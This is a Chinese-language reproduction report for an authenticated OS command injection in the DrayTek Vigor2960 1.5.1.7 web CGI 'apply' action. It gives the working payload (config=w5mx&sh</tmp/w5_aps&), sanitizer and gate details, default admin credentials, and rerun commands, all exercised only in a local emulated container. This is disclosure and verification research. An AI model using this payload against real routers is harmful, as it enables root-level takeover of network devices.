# VULN-apply-config-amp-cmdinj —— DrayTek Vigor2960 1.5.1.7 `action=apply` 把 `uci fchanges all <config>` 交给 popen 且清洗器保留单个 `&`（operator/admin 命令注入，复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=apply`（handler vaddr 0x24824）。会话门在 0x24834 把会话等级与 3 比较（`cmp r0,#3; ble`），即 **level > 3**：operator（level 4）和 admin（level 7）可过，level-1 被拒（`status 1`）
- 触发机理：handler 读表单参数 `config`，用 0xad38 清洗（把 `; % \` | > TAB LF CR` 换成 `+`，**保留单个 `&` 和 `<`**），再调 0x16d0c：`snprintf(buf, 0x400, "uci fchanges all %s", config)` 后 `popen(buf, "r")`。0x248a0 的第二处 `system()` 依赖 `/www/assets/types.xml`，1.5.1.7 没有该文件，所以唯一执行的 shell 是上面的 popen。`config = w5mx&sh</tmp/w5_aps&` 让命令行变成 `uci fchanges all w5mx&sh</tmp/w5_aps&`：`&` 断句，`<` 把容器内脚本喂给 `sh`
- 可观察现象（对照 → 触发）：
  - 对照 1：管理员 `config=w5mx`（良性）→ HTTP 200 `status 0`，无 marker
  - 对照 2：管理员 `config=w5mxsh</tmp/w5_aps`（去掉 `&`）→ HTTP 200 `status 0`，无 marker
  - 对照 3：level-1 会话发同样注入请求 → HTTP 200 `status 1`（被 level>3 门拒绝），无 marker
  - 触发：管理员 `config=w5mx&sh</tmp/w5_aps&` → HTTP 200 `status 0`，`/tmp/w5_ap_pwn` = `APPLY_MARKER` + `uid=0(root) gid=0(root)`
- 证据（本目录）：
  - `evidence/VULN-apply-config-amp-cmdinj.pcap` —— 122 帧真实 dumpcap 抓包（sha256 `0704e521fc2f396fa590c5059606706338a412bb8b048f1fce3286efd30bea81`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-apply-config-amp-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时 11s，nonce `RV-c96762334a16b524a1fdf5b1`）

## 2. 前置条件与边界

- 需要**level > 3 的已认证会话**（operator 或 admin）；本次动态触发用管理员会话（出厂默认口令，仅本地仿真环境）
- 出厂快照没有低权限账号，PoC 通过 `docker exec` 幂等追加测试账号 `w5user`（uid 705，主组 `user`(502)）到 `/fw/etc/persistence/data/passwd`，用于 level-1 对照组，并重置 `/fw/tmp/login_ip` 为 `{}`
- 容器内辅助脚本 `/fw/tmp/w5_aps`（`echo APPLY_MARKER >/tmp/w5_ap_pwn; id >>/tmp/w5_ap_pwn`）由 PoC 通过 `docker exec` 幂等写入（chmod 755）
- 注意：该 handler 的会话门是 **level > 3**（修正了更早一轮笔记里"level > 0"的说法——level > 0 的 `subs` 位点 0x248e0 属于未被引用的 helper 0x248d8）
- 只在 Docker + qemu-user 固件仿真验证，未上真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7）；容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`；本次验证实例是容器 `vigor2960-rv5`（宿主 18125→容器 80）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-apply-config-amp-cmdinj.py" --target http://127.0.0.1:18096 \
     --cve VULN-apply-config-amp-cmdinj --project "$PROJ" \
     --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 18125（抓包 filter `tcp port 18125`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-apply-config-amp-cmdinj.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头；容器名用 `--container` 或环境变量 `VIGOR_CONTAINER` 指定）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-apply-config-amp-cmdinj.pcap`，122 帧，18284 字节，sha256 `0704e521fc2f396fa590c5059606706338a412bb8b048f1fce3286efd30bea81`
- 本次运行 nonce：`RV-c96762334a16b524a1fdf5b1`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 8 次，证明抓包来自本次 PoC 运行）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:40Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18125`，started_at=`2026-12-22T04:08:29Z`，stopped_at=`2026-12-22T04:08:40Z`，tag=`rv-VULN-apply-config-amp-cmdinj-1797912509-2502147`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-c96762334a16b524a1fdf5b1`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，共 8 个 POST / 8 个 200 响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（admin/admin base64） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=get_validation_code` | 42 | 200 |
| 52 | `action=login`（w5user base64） | 56 | 200，`user` + Cookie |
| 64 | `action=apply&config=w5mx`，管理员（对照 1） | 70 | 200，`status 0` |
| 80 | `action=apply&config=w5mxsh</tmp/w5_aps`（无 `&`），管理员（对照 2） | 86 | 200，`status 0` |
| 96 | `action=apply&config=w5mx&sh</tmp/w5_aps&`，level-1 会话（对照 3） | 102 | 200，`status 1`（level>3 门） |
| 112 | 同注入请求，管理员会话（触发） | 118 | 200，`status 0`；容器 `/tmp/w5_ap_pwn` 出现 |

### 5.2 关键响应 / 日志

- 对照 1（admin `config=w5mx`）：HTTP 200 `{"response": {"status": 0,...}}`，`/tmp/w5_ap_pwn` 不存在
- 对照 2（admin `config=w5mxsh</tmp/w5_aps`，无 `&`）：HTTP 200 `status 0`，`/tmp/w5_ap_pwn` 不存在
- 对照 3（level-1 会话同注入请求）：HTTP 200 `{"response": {"status": 1,...}}`（被 level>3 门拒绝），无 marker
- 触发（admin `config=w5mx&sh</tmp/w5_aps&`）：HTTP 200 `status 0`；`docker exec vigor2960-rv5 cat /fw/tmp/w5_ap_pwn` →
  ```
  APPLY_MARKER
  uid=0(root) gid=0(root)
  ```
- PoC 每次请求都带 `X-Repro-Nonce: RV-c96762334a16b524a1fdf5b1`，该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + Cookie | 200 `admin`，带 `SESSION_ID_VIGOR` |
| 认证 | `action=login`（w5user） | 返回 `user` + Cookie | 200 `user`，带 `SESSION_ID_VIGOR` |
| 对照 1 | admin `apply config=w5mx` | 正常返回，无命令执行 | 200 `status 0`，无 marker |
| 对照 2 | admin `apply config=w5mxsh</tmp/w5_aps`（无 `&`） | `&` 缺失 → 不执行 | 200 `status 0`，无 marker |
| 对照 3 | level-1 同注入请求 | level>3 门拒绝 | 200 `status 1`，无 marker |
| 触发 | admin `apply config=w5mx&sh</tmp/w5_aps&` | `&` 断句 + `<` 喂脚本，root 执行 | 200 `status 0`，marker = `APPLY_MARKER` + `uid=0(root) gid=0(root)` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机
- 动态触发用的是管理员（level 7）会话；operator（level 4）过同一 level>3 门是静态/往轮证据的推论，本次未用 operator 会话复测
- 辅助脚本 `/fw/tmp/w5_aps` 由 PoC 通过 `docker exec` 预置（实验环境准备）；未走其它写文件路径
- 注入只执行 `echo` / `id` 写 marker；未做持久化或其它利用
- 未触发 0x248a0 的第二个 `system()`（其字符串依赖不存在的 `/www/assets/types.xml`）
- 低权限账号为实验预置（出厂快照无 user 组账号）
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt12/hunt/findings/VULN-apply-config-amp-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `apply` 0x24824（门 0x24834）、0x16d0c（格式化串 0x34d28 `uci fchanges all %s`，`popen@plt` 0xa8d8）、0xad38 清洗器、0x248a0 的 system（types.xml 0x33a4c）、死代码 0x248d8/0x248e0
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
